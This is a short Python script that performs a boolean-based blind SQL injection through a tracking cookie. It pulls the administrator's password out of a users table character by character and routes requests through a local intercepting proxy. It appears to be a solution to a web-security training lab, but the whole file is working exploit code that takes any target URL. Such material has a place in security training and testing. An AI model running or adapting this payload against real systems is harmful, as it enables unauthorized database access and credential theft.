import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def blind_sqli(s,url):
	password=""
	for i in range(1,21):
		for j in range(32,127):
			payload=f"' AND (SELECT ASCII(substring(password,{i},1)) from users where  username='administrator')='{j}'--"
			payload_enc=urllib.parse.quote(payload)
			cookies={'TrackingId':'2xgUDu9PkgWB7bFG'+payload_enc,'session':'7ebqg9izNwoagVD1MEDkDSKJQRJJO7dq'}
			r=s.get(url,cookies=cookies,verify=False,proxies=proxies)
			res=r.text
			if "Welcome back" in res:
				password+=chr(j)
				sys.stdout.write('\r'+password)
				sys.stdout.flush()
				break
			else:
				sys.stdout.write('\r'+password+chr(j))
				sys.stdout.flush()
	return password
def main():
	if len(sys.argv) != 2:
		print(f"Usage: python3 {sys.argv[0]} <target_url>")
		print(f"Example: python3 {sys.argv[0]} http://example.com/vulnerable_endpoint")
		sys.exit(1)
	url = sys.argv[1].rstrip("/")
	s=requests.Session()
	password=blind_sqli(s,url)
	if password:
		print("[+] The password is ",password)
	else:
		print("[+] Exploit failed.")
if __name__ == "__main__":
	main()
